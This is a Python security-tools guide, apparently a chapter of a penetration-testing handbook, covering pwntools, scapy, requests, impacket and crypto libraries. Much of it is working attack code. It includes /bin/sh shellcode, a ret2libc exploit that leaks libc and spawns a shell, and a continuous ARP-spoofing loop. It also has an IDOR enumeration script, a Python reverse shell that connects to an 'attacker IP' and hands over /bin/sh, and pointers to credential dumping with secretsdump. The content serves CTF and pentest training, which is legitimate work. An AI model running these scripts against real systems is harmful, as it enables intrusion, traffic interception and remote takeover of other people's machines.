# Python Security Tools Guide

Python is the lingua franca of security research and exploitation. This guide covers the essential Python libraries and tools for penetration testing, exploit development, and security research.

## Table of Contents
1. [Environment Setup](#environment-setup)
2. [pwntools](#pwntools)
3. [scapy](#scapy)
4. [requests](#requests)
5. [impacket](#impacket)
6. [cryptography](#cryptography)
7. [Quick Scripts](#quick-scripts)

## Environment Setup

### Activate Security Environment

```bash
# Activate the security Python environment
sec-python

# Or manually
source tools/scripting/sec-venv/bin/activate

# Verify installation
python3 -c "import pwn; print(pwn.__version__)"
```

### Installed Libraries

```bash
# List installed packages
pip list

# Key packages:
# - pwntools: CTF framework and exploit development
# - scapy: Packet manipulation
# - requests: HTTP library
# - impacket: Network protocols
# - cryptography/pycryptodome: Crypto
# - paramiko: SSH
# - beautifulsoup4: Web scraping
```

### Interactive Python

```bash
# IPython (enhanced Python shell)
ipython

# Jupyter Notebook (web-based)
jupyter notebook
```

## pwntools

### Overview
pwntools is a CTF framework and exploit development library. It simplifies writing exploits and interacting with processes/networks.

### Basic Usage

```python
from pwn import *

# Set context (architecture, OS, logging level)
context.arch = 'amd64'  # or 'i386', 'arm', etc.
context.os = 'linux'
context.log_level = 'debug'  # 'debug', 'info', 'warn', 'error'

# Create process
p = process('./binary')

# Connect to remote
r = remote('example.com', 1337)

# Interact with process
p.sendline(b'Hello')
data = p.recv()
p.interactive()  # Drop to interactive mode

# Close
p.close()
```

### Process Interaction

```python
from pwn import *

# Start process
p = process('./vuln')

# Send data
p.send(b'data')         # Send without newline
p.sendline(b'data')     # Send with newline
p.sendafter(b'prompt: ', b'response')  # Wait for prompt

# Receive data
data = p.recv()         # Receive available data
data = p.recvline()     # Receive until newline
data = p.recvuntil(b'marker')  # Receive until marker
data = p.recvall()      # Receive all until EOF

# Clean receive (strip)
data = p.clean()

# Interactive mode
p.interactive()
```

### Remote Connections

```python
from pwn import *

# Connect to service
r = remote('challenge.com', 1337)

# Use same methods as process
r.sendline(b'payload')
response = r.recvline()

# SSH connection
s = ssh(host='example.com', user='user', password='pass')
# or with key
s = ssh(host='example.com', user='user', keyfile='/path/to/key')

# Execute command
output = s.run('ls -la')

# Upload/download files
s.upload_file('local.txt', 'remote.txt')
s.download_file('remote.txt', 'local.txt')

# Create process over SSH
p = s.process('./binary')
```

### Packing and Unpacking

```python
from pwn import *

# Pack integers (little-endian by default)
p32(0x12345678)    # b'\x78\x56\x34\x12'
p64(0x123456789abcdef0)

# Unpack
u32(b'\x78\x56\x34\x12')  # 0x12345678
u64(data)

# Big-endian
context.endian = 'big'
p32(0x12345678)    # b'\x12\x34\x56\x78'
```

### Shellcode

```python
from pwn import *

# Set architecture
context.arch = 'amd64'

# Generate shellcode
shellcode = asm(shellcraft.sh())  # /bin/sh shell
shellcode = asm(shellcraft.cat('flag.txt'))  # Cat file

# x86 shellcode
context.arch = 'i386'
shellcode = asm(shellcraft.linux.sh())

# Custom assembly
shellcode = asm('''
    xor rax, rax
    push rax
    mov rdi, 0x68732f6e69622f
    push rdi
    mov rdi, rsp
    push rax
    push rdi
    mov rsi, rsp
    mov al, 59
    syscall
''')

# Disassemble
print(disasm(shellcode))
```

### Cyclic Patterns

```python
from pwn import *

# Generate cyclic pattern
pattern = cyclic(200)

# Find offset
offset = cyclic_find(0x61616172)  # or b'raaa'
print(f"Offset: {offset}")
```

### ROP (Return-Oriented Programming)

```python
from pwn import *

# Load ELF
elf = ELF('./binary')

# Create ROP object
rop = ROP(elf)

# Find gadgets
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

# Build chain
rop.raw(b'A' * offset)
rop.raw(pop_rdi)
rop.raw(elf.got['puts'])
rop.raw(elf.plt['puts'])
rop.raw(elf.symbols['main'])

# Get chain
payload = rop.chain()

# Or manually
payload = flat([
    b'A' * offset,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.symbols['main']
])
```

### ELF Manipulation

```python
from pwn import *

# Load binary
elf = ELF('./binary')

# Get addresses
main_addr = elf.symbols['main']
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

# Get sections
print(elf.sections)

# Search for strings
binsh = next(elf.search(b'/bin/sh'))

# Check security features
print(elf.checksec())

# Load libc
libc = ELF('./libc.so.6')
system_offset = libc.symbols['system']
```

### Example: Simple Buffer Overflow

```python
#!/usr/bin/env python3
from pwn import *

# Configuration
binary = './vuln'
context.arch = 'amd64'
context.log_level = 'info'

# Load ELF
elf = ELF(binary)

# Create process
if args.REMOTE:
    p = remote('challenge.com', 1337)
else:
    p = process(binary)

# Find offset (if unknown)
# p.sendline(cyclic(200))
# Wait for crash and check: cyclic_find(crash_value)

offset = 56

# Build payload
payload = flat([
    b'A' * offset,
    elf.symbols['win']  # Address of win function
])

# Send payload
p.sendline(payload)

# Get flag
p.interactive()
```

### Example: Ret2libc

```python
#!/usr/bin/env python3
from pwn import *

binary = './vuln'
context.arch = 'amd64'

elf = ELF(binary)
libc = ELF('./libc.so.6')
p = process(binary)

# Stage 1: Leak libc address
rop = ROP(elf)
rop.raw(b'A' * offset)
rop.puts(elf.got['puts'])
rop.main()

p.sendline(rop.chain())
p.recvuntil(b'output\n')
puts_leak = u64(p.recv(6).ljust(8, b'\x00'))

# Calculate libc base
libc.address = puts_leak - libc.symbols['puts']
log.info(f'libc base: {hex(libc.address)}')

# Stage 2: Call system("/bin/sh")
rop2 = ROP(elf)
rop2.raw(b'A' * offset)
rop2.system(next(libc.search(b'/bin/sh')))

p.sendline(rop2.chain())
p.interactive()
```

## scapy

### Overview
Scapy is a powerful packet manipulation library for network analysis and exploitation.

### Basic Usage

```python
from scapy.all import *

# Craft packet
packet = IP(dst="192.168.1.1")/ICMP()

# Send packet
send(packet)

# Send and receive
response = sr1(packet)

# Show packet
packet.show()

# Sniff packets
packets = sniff(count=10)
```

### Packet Creation

```python
from scapy.all import *

# ICMP ping
ping = IP(dst="8.8.8.8")/ICMP()

# TCP SYN
syn = IP(dst="192.168.1.1")/TCP(dport=80, flags="S")

# UDP
udp_packet = IP(dst="192.168.1.1")/UDP(dport=53)/Raw(load="data")

# ARP request
arp = ARP(pdst="192.168.1.0/24")

# DNS query
dns = IP(dst="8.8.8.8")/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname="example.com"))

# HTTP (requires additional data)
http = IP(dst="example.com")/TCP(dport=80)/"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n"
```

### Sending and Receiving

```python
from scapy.all import *

# Send (layer 3)
send(IP(dst="192.168.1.1")/ICMP())

# Send (layer 2)
sendp(Ether()/IP(dst="192.168.1.1")/ICMP())

# Send and receive one
ans = sr1(IP(dst="8.8.8.8")/ICMP())
ans.show()

# Send and receive multiple
ans, unans = sr(IP(dst="192.168.1.1")/TCP(dport=[80,443], flags="S"))

# For each answer
for sent, received in ans:
    print(f"Port {sent.dport}: {received.flags}")
```

### Sniffing

```python
from scapy.all import *

# Sniff 10 packets
packets = sniff(count=10)

# Sniff on interface
packets = sniff(iface="eth0", count=10)

# Sniff with filter (BPF syntax)
packets = sniff(filter="tcp port 80", count=10)

# Sniff with callback
def packet_callback(packet):
    if packet.haslayer(TCP):
        print(f"{packet[IP].src}:{packet[TCP].sport} -> {packet[IP].dst}:{packet[TCP].dport}")

sniff(prn=packet_callback, count=10)

# Sniff indefinitely
sniff(prn=lambda x: x.summary())
```

### Example: Port Scanner

```python
#!/usr/bin/env python3
from scapy.all import *

def scan_port(host, port):
    # SYN scan
    syn = IP(dst=host)/TCP(dport=port, flags="S")
    response = sr1(syn, timeout=1, verbose=0)

    if response is None:
        return "Filtered"
    elif response.haslayer(TCP):
        if response[TCP].flags == 0x12:  # SYN-ACK
            # Send RST to close connection
            rst = IP(dst=host)/TCP(dport=port, flags="R")
            send(rst, verbose=0)
            return "Open"
        elif response[TCP].flags == 0x14:  # RST-ACK
            return "Closed"
    return "Unknown"

# Scan ports
host = "192.168.1.1"
for port in [22, 80, 443, 8080]:
    status = scan_port(host, port)
    print(f"Port {port}: {status}")
```

### Example: ARP Spoofing (Authorized Testing Only!)

```python
#!/usr/bin/env python3
from scapy.all import *
import time

def arp_spoof(target_ip, gateway_ip):
    target_mac = getmacbyip(target_ip)
    gateway_mac = getmacbyip(gateway_ip)

    # Spoof target
    arp_target = ARP(op=2, pdst=target_ip, hwdst=target_mac,
                     psrc=gateway_ip)

    # Spoof gateway
    arp_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                      psrc=target_ip)

    print("Starting ARP spoofing...")
    while True:
        send(arp_target, verbose=0)
        send(arp_gateway, verbose=0)
        time.sleep(2)

# WARNING: Only use on authorized networks!
# target = "192.168.1.100"
# gateway = "192.168.1.1"
# arp_spoof(target, gateway)
```

## requests

### Overview
requests is the de facto standard for HTTP in Python. Essential for web application testing.

### Basic Usage

```python
import requests

# GET request
r = requests.get('http://example.com')

# POST request
r = requests.post('http://example.com/login',
                  data={'username': 'admin', 'password': 'pass'})

# Response
print(r.status_code)
print(r.headers)
print(r.text)        # Response body as string
print(r.content)     # Response body as bytes
print(r.json())      # Parse JSON response
```

### Advanced Features

```python
import requests

# Headers
headers = {'User-Agent': 'Mozilla/5.0'}
r = requests.get('http://example.com', headers=headers)

# Cookies
cookies = {'session': 'abc123'}
r = requests.get('http://example.com', cookies=cookies)

# Session (maintains cookies)
s = requests.Session()
s.post('http://example.com/login', data={'user': 'admin', 'pass': 'pass'})
r = s.get('http://example.com/dashboard')  # Uses login cookie

# Proxies
proxies = {
    'http': 'http://127.0.0.1:8080',
    'https': 'http://127.0.0.1:8080'
}
r = requests.get('http://example.com', proxies=proxies)

# Disable SSL verification (for testing only!)
r = requests.get('https://example.com', verify=False)

# Timeout
r = requests.get('http://example.com', timeout=5)

# File upload
files = {'file': open('shell.php', 'rb')}
r = requests.post('http://example.com/upload', files=files)

# JSON POST
r = requests.post('http://example.com/api',
                  json={'key': 'value'})

# Basic auth
r = requests.get('http://example.com',
                 auth=('username', 'password'))
```

### Example: Web Scraper

```python
#!/usr/bin/env python3
import requests
from bs4 import BeautifulSoup

def scrape_links(url):
    r = requests.get(url)
    soup = BeautifulSoup(r.text, 'html.parser')

    links = []
    for link in soup.find_all('a'):
        href = link.get('href')
        if href:
            links.append(href)

    return links

links = scrape_links('http://example.com')
for link in links:
    print(link)
```

### Example: API Testing

```python
#!/usr/bin/env python3
import requests

# Test API endpoint
base_url = 'http://api.example.com'

# Login
r = requests.post(f'{base_url}/auth/login',
                  json={'username': 'test', 'password': 'test'})
token = r.json()['token']

# Make authenticated request
headers = {'Authorization': f'Bearer {token}'}
r = requests.get(f'{base_url}/users', headers=headers)
users = r.json()

for user in users:
    print(f"User {user['id']}: {user['name']}")

# Test IDOR (Insecure Direct Object Reference)
for user_id in range(1, 100):
    r = requests.get(f'{base_url}/users/{user_id}', headers=headers)
    if r.status_code == 200:
        print(f"Access to user {user_id}: {r.json()}")
```

## impacket

### Overview
impacket is a collection of Python classes for working with network protocols, especially useful for Windows environments.

### Common Tools

```python
# SMB client
from impacket.smbconnection import SMBConnection

conn = SMBConnection('192.168.1.1', '192.168.1.1')
conn.login('user', 'password')
conn.listShares()
conn.listPath('C$', '/*')

# Example scripts (run from command line)
# psexec.py domain/user:pass@target
# smbclient.py domain/user:pass@target
# secretsdump.py domain/user:pass@target
```

## cryptography

### Basic Crypto Operations

```python
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
import hashlib

# Symmetric encryption (Fernet)
key = Fernet.generate_key()
f = Fernet(key)
encrypted = f.encrypt(b"Secret message")
decrypted = f.decrypt(encrypted)

# AES encryption
key = b'0123456789abcdef'  # 16 bytes for AES-128
iv = b'abcdefghijklmnop'
cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())

# Encrypt
encryptor = cipher.encryptor()
ciphertext = encryptor.update(b"Secret message  ") + encryptor.finalize()

# Decrypt
decryptor = cipher.decryptor()
plaintext = decryptor.update(ciphertext) + decryptor.finalize()

# Hashing
sha256 = hashlib.sha256(b"data").hexdigest()
md5 = hashlib.md5(b"data").hexdigest()
```

## Quick Scripts

### Script 1: Port Scanner

```python
#!/usr/bin/env python3
import socket
from concurrent.futures import ThreadPoolExecutor

def scan_port(host, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(1)
    result = sock.connect_ex((host, port))
    sock.close()
    return port if result == 0 else None

def scan_host(host, ports):
    with ThreadPoolExecutor(max_workers=50) as executor:
        results = executor.map(lambda p: scan_port(host, p), ports)

    open_ports = [p for p in results if p is not None]
    return open_ports

# Usage
host = "192.168.1.1"
ports = range(1, 1001)
open_ports = scan_host(host, ports)
print(f"Open ports: {open_ports}")
```

### Script 2: Directory Brute Forcer

```python
#!/usr/bin/env python3
import requests
from concurrent.futures import ThreadPoolExecutor

def check_path(url, path):
    full_url = f"{url}/{path}"
    try:
        r = requests.get(full_url, timeout=2)
        if r.status_code == 200:
            return (path, r.status_code)
    except:
        pass
    return None

def brute_dirs(url, wordlist):
    with open(wordlist) as f:
        paths = [line.strip() for line in f]

    with ThreadPoolExecutor(max_workers=10) as executor:
        results = executor.map(lambda p: check_path(url, p), paths)

    found = [r for r in results if r is not None]
    return found

# Usage
url = "http://example.com"
wordlist = "/usr/share/wordlists/dirb/common.txt"
found = brute_dirs(url, wordlist)
for path, code in found:
    print(f"[{code}] /{path}")
```

### Script 3: Reverse Shell

```python
#!/usr/bin/env python3
# For authorized testing only!
import socket
import subprocess
import os

HOST = '10.10.10.10'  # Attacker IP
PORT = 4444

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
```

### Script 4: Payload Generator

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'

def generate_payload(offset, target):
    payload = flat([
        b'A' * offset,
        target
    ])
    return payload

def generate_rop_chain(offset, gadgets, target):
    rop = ROP(ELF('./binary'))
    # Build chain...
    return rop.chain()

# Usage
payload = generate_payload(56, 0x400686)
print(payload.hex())
```

## Best Practices

### 1. Virtual Environment

Always use the security virtual environment:
```bash
sec-python
```

### 2. Error Handling

```python
try:
    r = requests.get(url, timeout=5)
    r.raise_for_status()
except requests.exceptions.RequestException as e:
    print(f"Error: {e}")
```

### 3. Logging

```python
import logging

logging.basicConfig(level=logging.INFO)
log = logging.getLogger(__name__)

log.info("Starting scan...")
log.debug("Debug information")
log.error("Error occurred")
```

### 4. Command-Line Arguments

```python
import argparse

parser = argparse.ArgumentParser()
parser.add_argument('target', help='Target host')
parser.add_argument('-p', '--port', type=int, default=80)
args = parser.parse_args()

print(f"Targeting {args.target}:{args.port}")
```

## Quick Reference

### pwntools
```python
p = process('./binary')
p = remote('host', port)
p.sendline(b'data')
data = p.recvline()
p.interactive()
```

### scapy
```python
packet = IP(dst="host")/TCP(dport=80)
send(packet)
packets = sniff(count=10)
```

### requests
```python
r = requests.get('http://example.com')
r = requests.post(url, data={...})
r.json()
```

---

Next: [Exploitation Guide](./06-exploitation.md)
